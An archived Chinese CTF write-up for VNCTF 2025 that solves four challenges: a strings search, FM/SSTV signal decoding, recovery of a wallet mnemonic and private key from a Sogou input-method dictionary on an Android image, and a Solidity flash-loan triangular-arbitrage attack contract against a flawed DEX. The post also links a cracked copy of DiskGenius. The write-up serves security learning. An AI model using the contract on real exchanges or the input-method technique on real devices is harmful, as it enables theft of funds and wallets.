---
title: VNCTF 2025(Jeopardy)
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/01/27/vnctf-2025-jeopardy
published_at: '2026-01-27'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: VNCTF 2025(Jeopardy) WriteUp 前言 由于很多题目都是…
license: 版权归原作者所有
content_hash: sha256:d869c9c68490bcae28f4bf9ed43f3ac81d36b0a9022dadb24691bab6d2d9db35
---

> **原文标题**：VNCTF 2025(Jeopardy)
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/01/27/vnctf-2025-jeopardy>
> **发布日期**：2026-01-27 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2026年1月27日2026年1月27日[CTF WriteUp](https://grrchmy.cn/category/ctf-writeup/)

# VNCTF 2025(Jeopardy) WriteUp

# 前言

由于很多题目都是依靠线上，所以aimind，Ekko目前无法复现，剩下的题目都有附件，不完全依靠线上环境。

# VN_Lang

```txt
我真是受够了往misc里塞异形文字了，所以我决定自创VN文字，你能读懂吗？

本题所给的附件中，main.rs为源代码，请下载exe文件进行解题，flag在exe中。
```

审查rust源码：

```rust
 // 渲染文本
    // Fake Flag lol
    let text1 = "VNCTF{VNCTF";
    let text2 = "VNCTFVNCTF";
    let text3 = "CTFVNCTFVN";
    let text4 = "VNFTCVNFTC";
    let text5 = "CTFVNCTFVN}";
    let (width, height) = window.get_size();
```

flag会被提前编译好到exe程序里，只需要用16进制工具搜寻关键词即可：

```
VNCTF{
```

也可以在linxu中使用该命令：

```bash
strings VN_Lang.exe | grep "VNCTF{"
```

```txt
VNCTF{1Faj6KBbwf9SUnqBcFHtrYUFBbU1pQta8t9Ojk81AiLGE}
```

# ezSignal

直接解压发现缺失文件，用7zip解压即可，得到一张 图片和没有后缀的文件，用010Editor打开，有明文，拿去询问AI得知：

这个文件内容是 **GNU Radio Companion (.grc)** 的源码文件。这是一种基于 XML/YAML 的格式，用于描述无线电信号处理的流程图。

那个没有后缀的文件，我们将其后缀改为.grc用GNU Radio打开即可

从流程图中看，我们需要两个文件flag1.txt和flag2.txt，但是附件里面除了grc文件还有一张图片，文件就藏在其中，用binwalk提取即可：

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ cd ezSignal_fix
┌──(kali㉿kali)-[~/Desktop/ezSignal_fix]
└─$ binwalk -e 1.png
DECIMAL       HEXADECIMAL     DESCRIPTION
91            0x5B            Zlib compressed data, compressed
6026          0x178A          Zip archive data, at least v2.0 to extract, compressed size: 176353626, uncompressed size: 194462208, name: flag1.txt
176359691     0xA83090B       Zip archive data, at least v2.0 to extract, compressed size: 177964480, uncompressed size: 194462208, name: flag2.txt
WARNING: One or more files failed to extract: either no utility was found or it's unimplemented
```

然后就能得到所需的两个文件，直接用脚本处理最后的音频(当然可以直接用GUN Radio处理)：

```python
import numpy as np
from scipy.io import wavfile

def main():
    print("[-] 正在加载数据，文件较大请稍候...")

    # 1. 读取解压出来的文件
    # 虽然叫 txt，但 GRC 存的是二进制 float32
    try:
        # 确保这两个文件在当前脚本目录下
        i_data = np.fromfile('flag1.txt', dtype=np.float32)
        q_data = np.fromfile('flag2.txt', dtype=np.float32)
    except FileNotFoundError:
        print("[!] 错误：找不到文件。请把 binwalk 提取出来的 flag1.txt 和 flag2.txt 放到这里。")
        return

    print(f"[-] 加载成功。数据点数: {len(i_data)}")

    # 2. 对齐长度
    min_len = min(len(i_data), len(q_data))
    i_data = i_data[:min_len]
    q_data = q_data[:min_len]

    # 3. 组合 IQ 信号 (I + jQ)
    print("[-] 正在合并信号...")
    iq_signal = i_data + 1j * q_data

    # 4. FM 解调
    print("[-] 正在进行 FM 解调...")
    # 相位差算法：y[n] = angle(x[n] * conj(x[n-1]))
    demodulated = np.angle(iq_signal[1:] * np.conj(iq_signal[:-1]))

    # 5. 保存音频
    # GRC分析结论：采样率为 192kHz (576k / 3)
    sample_rate = 192000
    output_filename = 'final_flag.wav'

    print("[-] 正在归一化并保存...")
    # 归一化防止爆音
    max_val = np.max(np.abs(demodulated))
    if max_val == 0:
        print("[!] 警告：解调结果全是静音。")
    else:
        # 放大一点音量，转为 16-bit 整数
        audio_out = (demodulated / max_val * 32767).astype(np.int16)
        wavfile.write(output_filename, sample_rate, audio_out)
        print(f"[+] 搞定！请播放: {output_filename}")
        print("    (提示：这是一个 192kHz 的音频，如果播放器不支持，可能需要用 Audacity 降采样)")

if __name__ == '__main__':
    main()
```

得到音频，识别到是SSTV信号，要用解码软件，电脑可以用RX-SSTV配合虚拟声卡或者手机外放。手机也可以，下载Robot36即可。

贴出结果：

![image-20251211145344311](./images/02.webp)

![](./images/03.webp)

得出结果。

# Echo Flowers

```bash
英语不好的114也想要学习区块链，于是通过自己编写的地址生成器生成了一个0x114514开头的地址助记词（默认路径m/44'/60'/0'/0/0），并将助记词导入了首次搭载四曲柔边直屏，采用居中对称式的圆环镜头+金属质感小银边设计，并辅以拉丝工艺打造的金属质感中框，主打“超防水，超抗摔，超耐用”，号称“耐用战神”的OPPO A5 Pro上作为数字钱包。不幸的是，114忘记了这部手机上数字钱包的密码，同时丢失了助记词。你能帮助114找回他的数字钱包吗？

本题附件下载地址：百度网盘 或 Google Drive

114使用的密码是强密码（在8-40字符之间，至少包含一个大写字母、一个小写字母、一个数字和一个特殊字符），因此暴力破解密码是不现实的。

附件是一个（通过Android-x86模拟的）手机镜像，建议使用VMWare虚拟机平台运行手机镜像，其它虚拟机平台可能会出现非预期的行为。

你应该从手机镜像中取证找回数字钱包。

附件中gift文件夹的内容不是解题所必需的。

FLAG格式：VNCTF{ETH地址0x114514d3CEc0bB872349a98e21526DbA041F08a9对应的私钥十六进制小写} . 例如，假设私钥是0xaabbcc，那么FLAG是VNCTF{aabbcc} .

提示:
1. 此题目与近期发布的SparkCat恶意软件无关。
2. 此题目中使用的数字钱包软件（imToken）为官方版本，数字钱包软件本身不存在缓存、记录、上传未加密的助记词、未加密的私钥、密码或其它恶意行为。
3. 预期解法不需要暴力破解任何东西。
3.5. 本题灵感来源于真实取证情景。
```

解压题目下载的附件，打开`echo_flowers.ovf`，然后创建虚拟机即可。

![image-20251211151449373](./images/04.webp)

打开钱包软件，尝试修改密码，注意到输入法不是安全键盘，而是搜狗输入法：

![image-20251211153145138](./images/05.webp)

注意到了**搜狗输入法（Sogou Input Method）**，并且题目提示“**真实取证情景**”，那么解题的核心思路就已经很明确了：

核心思路：利用输入法的用户词库/缓存/剪贴板记录来恢复助记词。

在真实取证和CTF中，如果无法攻破应用本身的加密（题目说了imToken没问题，密码又是强密码），那么**输入法（IME）**往往是最大的“内鬼”。当用户在手机上输入助记词时，输入法为了“智能联想”或“用户习惯记忆”，很可能会把这些单词记录在本地数据库中。

剪贴板没有内容，自带输入法没有查看剪贴板的功能。

![image-20251211153508385](./images/06.webp)

按Ait+F2进入命令行模式。似乎没有什么用。。。

用DiskGenius挂载虚拟机的存储，然后找到souguoome文件夹的dict文件夹，具体路径`/android-7.1-r5/data/data/com.sohu.inputmethod.sogouoem/files/`，发现有两个dict，`.dict`和`dict`,将这两个都保存下来，非专业版本用户会提示要钱，所以这里给出破解版（[DiskGenius完美破解版免费下载-DiskGenius永久破解版汉化版下载 v6.0.1.1645-当快软件园](https://www.downkuai.com/soft/182759.html)）

![image-20251211161953286](./images/07.webp)

直接保存即可，接下来就是对这两个文件夹进行分析：

![image-20251211162344692](./images/08.webp)

先看`dict`文件夹：

![image-20251211162725930](./images/09.webp)

结合文件名、修改时间以及搜狗输入法的机制，建议的**分析顺序**如下：

### 1. 首选目标：sgim_gd_usr.bin

- **理由**：文件名里的 usr 代表 **User (用户)**，通常用来存储用户的**自造词**或**输入习惯**。题目中说输入法会“记录用户输入的单词”，这个文件是嫌疑最大的。
- **修改时间**：注意它的时间是 8:43，和你列表里最新的时间一致，说明最后关机前它被写入过数据。
- **操作**：用 VS Code 打开 -> Reopen with Encoding -> **UTF-16 LE**。

### 2. 次选目标：sgim_gd_keycr.bin

- **理由**：这是最大的文件（2.4MB），且时间也是最新的 8:43。keycr 可能代表 Key Correction（按键纠错）或者 Core 记录。如果 usr.bin 里只有零散的词，这里面可能包含更完整的上下文或历史记录。
- **操作**：同样用 **UTF-16 LE** 打开并搜索。

### 3. 备选目标：sgim_gd_usrbg.bin

- **理由**：usrbg 通常指 User Bigram（用户二元词组关系），也就是题目提到的“联想”功能（输入A联想B）。这里面可能记录了单词之间的顺序关系（比如输入 apple 联想到 banana）。

用vscode打开的话会看到很多乱码，虽然关键信息就有可能藏在这里面，所以用一个自动化脚本，帮助我们历遍每个文件查找助记单词。

![image-20251211163601291](./images/10.webp)

现在给出脚本，脚本要放在`dict`目录下：

```python
import os
import re

def extract_strings_from_bin(filepath):
    """从二进制文件中提取 UTF-16 LE 编码的英文字符串"""
    with open(filepath, 'rb') as f:
        content = f.read()

    # 正则解释：
    # (?:[\x20-\x7E]\x00){3,}
    # 匹配连续出现3次以上的 [ASCII字符 + 00字节] 的组合
    # 这是 UTF-16 LE 编码英文的典型特征
    pattern = re.compile(b'(?:[\x20-\x7E]\x00){4,}')

    matches = pattern.findall(content)

    words_found = []
    for m in matches:
        try:
            # 解码并去除空字符
            s = m.decode('utf-16-le')
            # 过滤掉杂质，只保留纯英文单词
            if re.match(r'^[a-zA-Z ]+$', s):
                words_found.append(s)
        except:
            continue
    return words_found

# 获取当前目录下所有的 .bin 文件
current_dir = os.path.dirname(os.path.abspath(__file__))
files = [f for f in os.listdir(current_dir) if f.endswith('.bin')]

print(f"正在扫描 {current_dir} 下的文件...\n")

for file in files:
    path = os.path.join(current_dir, file)
    strings = extract_strings_from_bin(path)

    if strings:
        print(f"📄 文件: {file}")
        print("-" * 30)
        # 打印找到的内容
        for s in strings:
            # 这里的筛选是为了只显示看起来像单词的内容
            if len(s) > 2:
                print(s)
        print("\n")

print("扫描结束。请在上面输出的结果中寻找 12 个连续的英文单词。")
```

最后得到结果：

```bash
D:\Python\python.exe C:\Users\Tian\Downloads\echo_flowers\dict\find_mian.py
正在扫描 C:\Users\Tian\Downloads\echo_flowers\dict 下的文件...

📄 文件: sgim_gd_usr.bin
------------------------------
ranch
only
space
define
laundry
carpet
muscle
ramp
high
twenty
couch
fashion

扫描结束。请在上面输出的结果中寻找 12 个连续的英文单词。
```

所以助记单词就是`ranch only space define laundry carpet muscle ramp high twenty couch fashion`

在线转换成密钥即可，给出转化地址(https://iancoleman.io/bip39/#chinese_simplified)，记得修改货币类型为ETH

![image-20251211164429321](./images/11.webp)

往下拉：

![image-20251211164730713](./images/12.webp)

1. **核对地址 (Address)**
   表格第一行（Path m/44’/60’/0’/0/0）的地址显示为：
   `0x114514d3CEc0bB872349a98e21526DbA041F08a9`
   这与题目描述中要求的地址 **完全一致**。
2. **获取私钥 (Private Key)**
   既然地址对上了，那么同一行右边的 **Private Key** 就是要找的答案。
   截图上显示的私钥是：
   `0x6433c196bb66b0d8ce3aa072d794822fd87edfbc3a30e2f2335a3fb437eb3cda`

按照题目要求最后flag就是：

`VNCTF{6433c196bb66b0d8ce3aa072d794822fd87edfbc3a30e2f2335a3fb437eb3cda}`

# Something for nothing

```bash
今天我们隆重推出VNB和WMB！嗯...好像交易所的实现有不太对的地方？

稍加利用也许能拿到怪东西？

提示:
1. 三角套利
```

三角套利的大概意思就是：

```bash
用 100 A 换成 100 B。
用 100 B 换成 100 C。
用 100 C 换成 200 A。
净赚 100 A。
重复这个过程，直到达到题目要求的获胜条件。
```

在哪里发现三角套利？

三角套利的逻辑在 **src/Check.sol** ：

```solidity
// Pool 0: USDT 和 VNB
dex.createLiquidityPool(address(USDT), address(VNB));
dex.addLiquidity(0, 10000 ether, 100_000 ether);
// 💡 分析: 10,000 USDT : 100,000 VNB
// 意味着: 1 USDT = 10 VNB

// Pool 1: VNB 和 WMB
dex.createLiquidityPool(address(VNB), address(WMB));
dex.addLiquidity(1, 100_000 ether, 100_000 ether);
// 💡 分析: 100,000 VNB : 100,000 WMB
// 意味着: 1 VNB = 1 WMB

// Pool 2: USDT 和 WMB
dex.createLiquidityPool(address(USDT), address(WMB));
dex.addLiquidity(2, 10_000 ether, 10_000 ether);
// 💡 分析: 10,000 USDT : 10,000 WMB
// 意味着: 1 USDT = 1 WMB
```

所以三角套利的逻辑就是：

```bash
1 USDT -> 10 VNB
10 VNB -> 10 WMB
10 WMB -> 10 USDT
```

经过三角套利之后1USDT变为10USDT。

在sol代码中发现能调用闪电贷，有本金就能去空手套白狼。最后paylaod:

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface IERC20 {
    function balanceOf(address account) external view returns (uint256);
    function transfer(address recipient, uint256 amount) external returns (bool);
    function approve(address spender, uint256 amount) external returns (bool);
}

interface ISimpleDEX {
    function swap(uint256 ammIndex, uint256 amountIn, bool isToken0) external;
    // 根据官方 WP，闪电贷函数只要两个参数
    function flashLoan(uint256 amount, address token) external;
}

contract AttackContract {
    address token0; // USDT
    address token1; // VNB
    address token2; // WMB
    address dex;
    address profitReceiver;

    // CheckRun 调用入口
    function attack(address _token0, address _token1, address _token2, address _dex, address _profitReceiver) external {
        token0 = _token0;
        token1 = _token1;
        token2 = _token2;
        dex = _dex;
        profitReceiver = _profitReceiver;

        // 1. 发起闪电贷
        // 官方 WP 显示只需要借钱，不需要 data，也不需要改流动性
        // 我们借 1000 就足够产生正利润了
        ISimpleDEX(dex).flashLoan(1000 ether, token0);
    }

    // !关键修改!：必须匹配官方 WP 中的回调函数签名
    function executeOperation(uint256 amount, address token) external {
        // 2. 授权
        IERC20(token0).approve(dex, type(uint256).max);
        IERC20(token1).approve(dex, type(uint256).max);
        IERC20(token2).approve(dex, type(uint256).max);

        // --- 简单三角套利 ---

        // Step 1: USDT -> VNB (Pool 0)
        ISimpleDEX(dex).swap(0, amount, true);

        // Step 2: VNB -> WMB (Pool 1)
        uint256 balVNB = IERC20(token1).balanceOf(address(this));
        ISimpleDEX(dex).swap(1, balVNB, true);

        // Step 3: WMB -> USDT (Pool 2)
        uint256 balWMB = IERC20(token2).balanceOf(address(this));
        ISimpleDEX(dex).swap(2, balWMB, false);

        // --- 结束 ---

        // 3. 还款与利润
        // 假设 DEX 是通过 approve 扣款（Standard）
        // 利润转走
        uint256 currentBal = IERC20(token0).balanceOf(address(this));

        // 官方 WP 逻辑里，闪电贷可能是自动扣除 amount，或者需要我们留足钱
        // 只要我们把多余的利润转走即可
        if (currentBal > amount) {
            IERC20(token0).transfer(profitReceiver, currentBal - amount);
        }
    }
}
```

[VNCTF 2025(Jeopardy)](https://grrchmy.cn/2026/01/27/vnctf-2025-jeopardy/)
<https://grrchmy.cn/2026/01/27/vnctf-2025-jeopardy/>

作者
:   清屿

发布于
:   2026年1月27日

更新于
:   2026年1月27日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际

[#VNCTF](https://grrchmy.cn/tag/vnctf/)
